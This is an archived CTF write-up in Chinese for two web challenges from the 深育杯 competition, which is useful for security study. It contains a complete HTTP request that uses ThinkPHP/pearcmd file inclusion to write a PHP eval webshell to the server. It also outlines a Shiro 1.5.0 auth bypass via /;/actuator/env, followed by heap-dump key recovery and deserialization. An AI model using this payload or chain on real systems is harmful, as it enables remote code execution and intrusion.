---
title: 深育杯Web Writeup→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/YXs3VzrWg
published_at: '2021-11-15'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- Web安全
summary: 湖湘杯Web
license: 版权归原作者所有
content_hash: sha256:dc1c609524a7d3a3429875943183de36ff5fa1d45131cf37c5161a49e6927fb5
---

> **原文标题**：深育杯Web Writeup→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/YXs3VzrWg>
> **发布日期**：2021-11-15 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Web

## easywill

TP Nday文件包含

```
GET /?+config-create+/&name=cfile&value=/usr/local/lib/php/pearcmd.php&/<?=eval($_POST[1]);?>+/tmp/hello.php HTTP/1.1
Host: eci-2ze6yq2cnbmg51st9iod.cloudeci1.ichunqiu.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:47.0) Gecko/20100101 Firefox/47.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Cookie: __jsluid_h=30528b3933fbcb220b43f1e3f659db2a; PHPSESSID=31fd5c83e847bbaefce9c16b2a6f9bee
Connection: close
```

## Pentest in Autumn

给了pom.xml

发现有actuator。在spring2版本是actuator/env。访问有权限验证。shiro 1.5.0

/;/actuator/env即可。不能post。但是有shiro依赖。可以考虑shiro反序列化

dump下内存。用工具拿到shiro的key。base64下。指定key一把锁

##

下一篇：
[深育杯Web Writeup→](https://guokeya.github.io/post/tzJOnG7RX/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
